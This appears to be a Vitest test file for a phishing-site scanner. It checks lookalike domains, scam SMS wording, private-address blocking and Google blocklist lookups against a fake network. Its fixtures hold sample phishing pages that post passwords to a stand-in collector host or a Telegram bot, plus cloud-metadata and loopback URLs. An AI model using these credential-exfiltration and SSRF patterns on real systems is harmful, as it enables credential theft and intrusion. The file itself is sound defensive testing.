// @vitest-environment node
import { describe, expect, it } from "vitest";
import { runScan } from "../../supabase/functions/_shared/scan/index.ts";
import { googleSignal } from "../../supabase/functions/_shared/scan/checks/reputation.ts";
import { findLookalike } from "../../supabase/functions/_shared/scan/checks/lookalike.ts";
import { analyzeText, extractLinks } from "../../supabase/functions/_shared/scan/text.ts";
import { isPrivateIp } from "../../supabase/functions/_shared/scan/net.ts";
import { parseTarget } from "../../supabase/functions/_shared/scan/url.ts";
import { structureSignals } from "../../supabase/functions/_shared/scan/checks/structure.ts";
import { UserError } from "../../supabase/functions/_shared/errors.ts";
import { recordingFetch, replayFetch } from "../../supabase/functions/_shared/scan/recording.ts";

const NOW = new Date("2026-12-19T00:00:00Z");
const daysAgo = (days: number) => new Date(NOW.getTime() - days * 86400000).toISOString();

type Route = (url: string, init?: RequestInit) => Response | Promise<Response>;

/** A fake internet: the first matching prefix answers. Unknown URLs fail like a network error. */
function fakeFetch(routes: Record<string, Route>) {
  return async (url: string, init?: RequestInit) => {
    const key = Object.keys(routes).find((prefix) => url.startsWith(prefix));
    if (!key) throw new TypeError(`fetch failed: no route for ${url}`);
    return routes[key](url, init);
  };
}

const json = (body: unknown, status = 200) => new Response(JSON.stringify(body), { status, headers: { "content-type": "application/json" } });
const html = (body: string, status = 200) => new Response(body, { status, headers: { "content-type": "text/html; charset=utf-8" } });
const dns = (ip: string) => () =>
  json({ Status: 0, Answer: [{ name: "x", type: 1, data: ip }] });

describe("lookalike detection", () => {
  const check = (input: string) => findLookalike(parseTarget(input))?.severity ?? "none";

  it("flags faked letters, brand subdomains and scam words", () => {
    expect(check("paypa1.com")).toBe("danger");
    expect(check("g00gle.com")).toBe("danger");
    expect(check("paypal.com.secure-check.xyz")).toBe("danger");
    expect(check("hdfc-kyc-update.in")).toBe("danger");
    expect(check("paypalsecure-login.com")).toBe("danger");
    expect(check("netfliix.com")).toBe("danger");
  });

  it("leaves real brands and ordinary words alone", () => {
    expect(check("paypal.com")).toBe("none");
    expect(check("www.google.co.in")).toBe("none");
    expect(check("stream.com")).toBe("none");
    expect(check("applebees.com")).toBe("none");
    expect(check("s3.amazonaws.com")).toBe("none");
    expect(check("wikipedia.org")).toBe("none");
  });

  it("judges the site's own name on free hosting platforms", () => {
    expect(check("paypal-login.vercel.app")).toBe("danger");
    expect(check("sbi-kyc.netlify.app")).toBe("danger");
    expect(check("microsoft.github.io")).toBe("warning");
    expect(check("my-portfolio.github.io")).toBe("none");
    expect(parseTarget("x.pages.dev").platform).toBe("pages.dev");
    expect(parseTarget("docs.google.com/forms/d/abc/viewform").platform).toBe("Google Forms");
    expect(parseTarget("www.google.com").platform).toBeNull();
  });
});

describe("text analysis", () => {
  const sms =
    "Dear customer, your SBI account will be blocked within 24 hours. Update your KYC now at sbi-kyc-verify.top/login or call support. Do not share OTP.";

  it("finds scam patterns", () => {
    const ids = analyzeText(sms).map((f) => f.id);
    expect(ids).toEqual(expect.arrayContaining(["urgency", "account-threat", "credential-request"]));
  });

  it("extracts bare domains but not emails or file names", () => {
    expect(extractLinks(`${sms} Mail help@bank.com, see report.pdf`)).toEqual(["https://sbi-kyc-verify.top/login"]);
    expect(extractLinks("Visit https://www.example.org/a?b=1.")).toEqual(["https://www.example.org/a?b=1"]);
  });

  it("finds nothing in an ordinary message", () => {
    expect(analyzeText("Hey, are we still meeting for lunch tomorrow at 1?")).toEqual([]);
  });
});

describe("private network protection", () => {
  it("recognises internal addresses", () => {
    for (const ip of ["127.0.0.1", "10.1.2.3", "192.168.0.10", "172.20.1.1", "169.254.169.254", "::1", "fd00::1", "::ffff:10.0.0.1"]) {
      expect(isPrivateIp(ip), ip).toBe(true);
    }
    for (const ip of ["8.8.8.8", "140.82.112.3", "2606:4700::1111"]) expect(isPrivateIp(ip), ip).toBe(false);
  });

  it("flags links to internal addresses as danger, however they're written", () => {
    for (const input of ["http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:8080/", "http://0x7f.1/", "http://[::1]/", "http://192.168.1.1/"]) {
      const ids = structureSignals(parseTarget(input)).filter((s) => s.status === "danger").map((s) => s.id);
      expect(ids, input).toContain("private-address");
    }
    expect(structureSignals(parseTarget("http://8.8.8.8/")).map((s) => s.id)).not.toContain("private-address");
  });

  it("marks bad input as an error safe to show people", () => {
    expect(() => parseTarget("")).toThrow(UserError);
    expect(() => parseTarget("ftp://example.com")).toThrow(UserError);
  });
});

describe("runScan", () => {
  it("rates a fresh brand phishing page as dangerous", async () => {
    const fetch = fakeFetch({
      "https://dns.google/resolve?name=_dmarc": () => json({ Status: 3 }),
      "https://dns.google/resolve?name=paypa1-login.xyz&type=A": dns("203.0.113.10"),
      "https://dns.google/resolve": () => json({ Status: 0, Answer: [] }),
      "https://rdap.org/domain/": () => json({ events: [{ eventAction: "registration", eventDate: daysAgo(3) }] }),
      "https://crt.sh/": () => json([{ not_before: daysAgo(2).slice(0, 19), issuer_name: "C=US, O=Let's Encrypt, CN=R11" }]),
      "https://safebrowsing.googleapis.com/": () => json({}),
      "https://paypa1-login.xyz/": () =>
        html(`<title>PayPal: Log in to your account</title>
          <form action="https://collector.example.net/p.php"><input name="email"><input type="password" name="pw"></form>
          <p>Your account has been suspended. Verify your account within 24 hours.</p>`),
    });
    const report = await runScan("paypa1-login.xyz", { SAFE_BROWSING_API_KEY: "test" }, { fetch, now: () => NOW });
    const ids = report.signals.filter((s) => s.status === "danger").map((s) => s.id);
    expect(ids).toEqual(expect.arrayContaining(["lookalike", "domain-age", "brand-login", "offsite-form"]));
    expect(report.verdict).toBe("dangerous");
    expect(report.riskScore).toBeGreaterThanOrEqual(75);
  });

  it("trusts a Google blocklist hit even when everything else looks fine", async () => {
    const fetch = fakeFetch({
      "https://dns.google/resolve": dns("203.0.113.20"),
      "https://rdap.org/domain/": () => json({ events: [{ eventAction: "registration", eventDate: daysAgo(4000) }] }),
      "https://crt.sh/": () => json([]),
      "https://safebrowsing.googleapis.com/": () => json({ threats: [{ url: "old-hacked-site.com/", threatTypes: ["MALWARE"] }], cacheDuration: "300s" }),
      "https://old-hacked-site.com/": () => html("<title>Recipes</title>"),
    });
    const report = await runScan("old-hacked-site.com", { SAFE_BROWSING_API_KEY: "test" }, { fetch, now: () => NOW });
    expect(report.verdict).toBe("dangerous");
    expect(report.headline).toBe("Suspected dangerous site. Don't open it. Advisory provided by Google.");
  });

  it("asks Safe Browsing v5 in the documented form", async () => {
    let asked = "";
    const signal = await googleSignal(async (url) => ((asked = url), json({ cacheDuration: "300s" })), { SAFE_BROWSING_API_KEY: "k&y" }, ["https://a.com/?x=1&y=2", "https://b.com/"]);
    const url = new URL(asked);
    expect(url.origin + url.pathname).toBe("https://safebrowsing.googleapis.com/v5/urls:search");
    expect(url.searchParams.getAll("urls")).toEqual(["https://a.com/?x=1&y=2", "https://b.com/"]);
    expect(url.searchParams.get("alt")).toBe("json");
    expect(url.searchParams.get("key")).toBe("k&y");
    expect(signal).toMatchObject({ status: "ok", source: { name: "Google Safe Browsing" } });
    expect(signal.advisory).toBeUndefined();
  });

  it("words Google warnings the way Google's terms ask", async () => {
    const signal = await googleSignal(async () => json({ threats: [{ url: "bad.com/", threatTypes: ["SOCIAL_ENGINEERING", "MALWARE"] }], cacheDuration: "300s" }), { SAFE_BROWSING_API_KEY: "k" }, ["https://bad.com/"]);
    expect(signal.status).toBe("danger");
    expect(signal.summary).toBe("Google lists this site as suspected phishing or scam and malware. It may be unsafe to open.");
    expect(signal.advisory).toMatchObject({ text: "Advisory provided by Google", url: expect.stringContaining("/advisory") });
    expect(signal.advisory!.learnMore.map((l) => l.label)).toEqual(["About phishing", "About malware"]);
    expect(Date.parse(signal.advisory!.expiresAt!)).toBeGreaterThan(Date.now());
  });

  it("says why Google refused, without the key or project", async () => {
    const refused = async () => json({ error: { status: "PERMISSION_DENIED", message: "project 123 key abc", details: [{ reason: "BILLING_DISABLED" }] } }, 403);
    await expect(googleSignal(refused, { WEB_RISK_API_KEY: "k" }, ["https://a.com/"])).rejects.toThrow(/^Web Risk returned HTTP 403 \(BILLING_DISABLED\)$/);
  });

  it("uses Safe Browsing when Web Risk fails and both keys are set", async () => {
    const fetch = async (url: string) => (url.includes("webrisk") ? json({}, 403) : json({ threats: [{ url: "bad.com/", threatTypes: ["MALWARE"] }], cacheDuration: "300s" }));
    const signal = await googleSignal(fetch, { WEB_RISK_API_KEY: "k", SAFE_BROWSING_API_KEY: "k" }, ["https://bad.com/"]);
    expect(signal).toMatchObject({ status: "danger", source: { name: "Google Safe Browsing" } });
  });

  it("ignores entries with threat types it doesn't know", async () => {
    const signal = await googleSignal(async () => json({ threats: [{ url: "x.com/", threatTypes: ["MALWARE", "SOMETHING_NEW"] }] }), { SAFE_BROWSING_API_KEY: "k" }, ["https://x.com/"]);
    expect(signal.status).toBe("ok");
  });

  it("reuses a Safe Browsing answer until it expires, and never reuses a failure", async () => {
    let calls = 0;
    const reply = [json({}, 503), json({ cacheDuration: "300s" }), json({ cacheDuration: "0s" }), json({})];
    const fetch = async () => reply[calls++];
    const env = { SAFE_BROWSING_API_KEY: "k" };
    await expect(googleSignal(fetch, env, ["https://a.com/"])).rejects.toThrow("Safe Browsing returned HTTP 503");
    await googleSignal(fetch, env, ["https://a.com/"]);
    await googleSignal(fetch, env, ["https://a.com/"]);
    expect(calls).toBe(2);
    await googleSignal(fetch, env, ["https://b.com/"]);
    await googleSignal(fetch, env, ["https://b.com/"]);
    expect(calls).toBe(4);
  });

  it("finds no red flags on an established site", async () => {
    const fetch = fakeFetch({
      "https://dns.google/resolve?name=_dmarc": () => json({ Status: 0, Answer: [{ name: "x", type: 16, data: "v=DMARC1; p=reject" }] }),
      "https://dns.google/resolve?name=example-shop.com&type=MX": () => json({ Status: 0, Answer: [{ name: "x", type: 15, data: "10 mx.example-shop.com." }] }),
      "https://dns.google/resolve?name=example-shop.com&type=TXT": () => json({ Status: 0, Answer: [{ name: "x", type: 16, data: '"v=spf1 -all"' }] }),
      "https://dns.google/resolve": dns("203.0.113.30"),
      "https://rdap.org/domain/": () => json({ events: [{ eventAction: "registration", eventDate: daysAgo(3650) }] }),
      "https://crt.sh/": () => json([{ not_before: daysAgo(40).slice(0, 19), issuer_name: "C=US, O=DigiCert Inc, CN=x" }]),
      
      "https://safebrowsing.googleapis.com/": () => json({}),
      "http://example-shop.com/": () => new Response(null, { status: 301, headers: { location: "https://www.example-shop.com/" } }),
      "https://www.example-shop.com/": () => html("<title>Example Shop</title><p>Handmade mugs.</p>"),
    });
    const report = await runScan("http://example-shop.com", { SAFE_BROWSING_API_KEY: "k" }, { fetch, now: () => NOW });
    expect(report.finalUrl).toBe("https://www.example-shop.com/");
    expect(report.verdict).toBe("no_red_flags");
    expect(report.signals.find((s) => s.id === "redirects")?.status).toBe("ok");
  });

  it("refuses to open addresses on a private network", async () => {
    const fetch = fakeFetch({
      "https://dns.google/resolve": dns("169.254.169.254"),
      "https://rdap.org/domain/": () => json({}, 404),
      "https://crt.sh/": () => json([]),
    });
    let opened = false;
    const guarded = async (url: string, init?: RequestInit) => {
      if (url.startsWith("https://internal.example.com")) opened = true;
      return fetch(url, init);
    };
    const report = await runScan("internal.example.com", {}, { fetch: guarded, now: () => NOW });
    expect(opened).toBe(false);
    expect(report.signals.find((s) => s.id === "page")?.summary).toMatch(/private network/);
  });

  it("explains bad input in plain words", async () => {
    await expect(runScan("ftp://example.com/file", {}, { fetch: fakeFetch({}) })).rejects.toThrow(/http and https/);
    await expect(runScan("not a url", {}, { fetch: fakeFetch({}) })).rejects.toThrow();
  });

  it("replays a recorded scan with the same result, without API keys in the recording", async () => {
    const live = fakeFetch({
      "https://dns.google/resolve": dns("203.0.113.40"),
      "https://rdap.org/domain/": () => json({ events: [{ eventAction: "registration", eventDate: daysAgo(1) }] }),
      "https://crt.sh/": () => json([]),
      "https://webrisk.googleapis.com/": () => json({ threat: { threatTypes: ["SOCIAL_ENGINEERING"] } }),
      "https://paypa1.com/": () => html("<title>PayPal</title><input type=password>"),
    });
    const recorder = recordingFetch(live);
    const first = await runScan("paypa1.com", { WEB_RISK_API_KEY: "secret-key" }, { fetch: recorder.fetch, now: () => NOW });
    expect(JSON.stringify(recorder.responses)).not.toContain("secret-key");
    const again = await runScan("paypa1.com", { WEB_RISK_API_KEY: "other" }, { fetch: replayFetch(recorder.responses), now: () => NOW });
    expect(again.verdict).toBe(first.verdict);
    expect(again.signals.map((s) => s.status)).toEqual(first.signals.map((s) => s.status));
  });

  it("spots cloaking and phishing-kit traces", async () => {
    const fetch = fakeFetch({
      "https://dns.google/resolve": dns("203.0.113.50"),
      "https://rdap.org/domain/": () => json({ events: [{ eventAction: "registration", eventDate: daysAgo(400) }] }),
      "https://crt.sh/": () => json([]),
      "https://parcel-track-demo.com/": (_url, init) => {
        const ua = new Headers(init?.headers).get("user-agent") ?? "";
        return /Mobile/.test(ua)
          ? html(`<title>Delivery failed</title><input type="password"><script>fetch("https://api.telegram.org/bot123:abc/sendMessage")</script>`)
          : html("<title>Under construction</title>", 404);
      },
    });
    const report = await runScan("parcel-track-demo.com", {}, { fetch, now: () => NOW });
    expect(report.signals.find((s) => s.id === "cloaking")?.status).toBe("warning");
    // The desktop fetch saw the harmless page, so the kit trace only shows in the phone version.
    expect(report.verdict).not.toBe("no_red_flags");
  });

  it("flags a page that posts passwords to a Telegram bot", async () => {
    const fetch = fakeFetch({
      "https://dns.google/resolve": dns("203.0.113.51"),
      "https://rdap.org/domain/": () => json({ events: [{ eventAction: "registration", eventDate: daysAgo(400) }] }),
      "https://crt.sh/": () => json([]),
      "https://login-portal-demo.com/": () => html(`<title>Sign in</title><form><input type="password"></form><script>fetch("https://api.telegram.org/bot1:x/sendMessage")</script>`),
    });
    const report = await runScan("login-portal-demo.com", {}, { fetch, now: () => NOW });
    expect(report.signals.find((s) => s.id === "phishing-kit")?.status).toBe("danger");
    expect(report.signals.some((s) => s.id === "page-content" && s.status === "ok")).toBe(false);
  });
});
